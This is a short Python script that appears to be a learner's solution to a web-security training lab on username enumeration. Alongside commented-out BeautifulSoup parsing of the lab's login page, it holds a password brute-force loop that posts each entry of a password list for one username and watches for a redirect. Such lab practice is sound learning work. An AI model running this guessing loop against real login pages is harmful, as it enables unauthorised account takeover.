import requests
from bs4 import BeautifulSoup

url = "https://0ab800dd04f07ceb80da3a4100e2002f.web-security-academy.net/login"

r = requests.get(url)
#print(f"body: {r.request.body}\n")
#print(f"text: {r.text}\n")

#-------------------------- BEAUTIFULSOUP
soup = BeautifulSoup(r.text, 'html.parser')

#--- TITLE
#print(f"sayfa basligi: {soup.title.text}\n")

#--- ALL LINKS
#print(f"linkler: {soup.find_all('a')}\n")

#--- WHERE FIRST LINK GO
#print(f"ilk link: {soup.find_all('a')[0].get('href')}\n")

#--- SECRET TOKEN
#print(f"gizi token: {soup.find("input",{'name','csrf-token'})}\n")

#--------------------------- FIND USERNAME
#print(f"username: {soup.find("input")}\n")

#--------------------------- STARTING ATTACK
"""
print("[*]starting attack...")
target_username = "arizona"
with open("passwd_list.txt","r") as dosya:
	for satir in dosya:
		pswd = satir.strip()
				
		payload = {"username": target_username, "password": pswd}
		
		r2 = requests.post(url, data=payload, allow_redirects=False)
		if "Incorrect password" in r2.text:
			print(f"password: {pswd}")
		else:
			if r2.status_code==302:
				print(f"kullanici parolası bulundu: {pswd}")
				break

"""
#--------------------------- LAB-1 USERNAME ENUMERATION VIA DIFFERENT RESPONSES SOLVED
payload = {"username": "arizona", "password": "asdfgh"}
r3 = requests.post(url, data =payload)
print("STARTING ATTACK")
if r3.status_code == 200:
	print("into successful")
else:
	print("into failed")
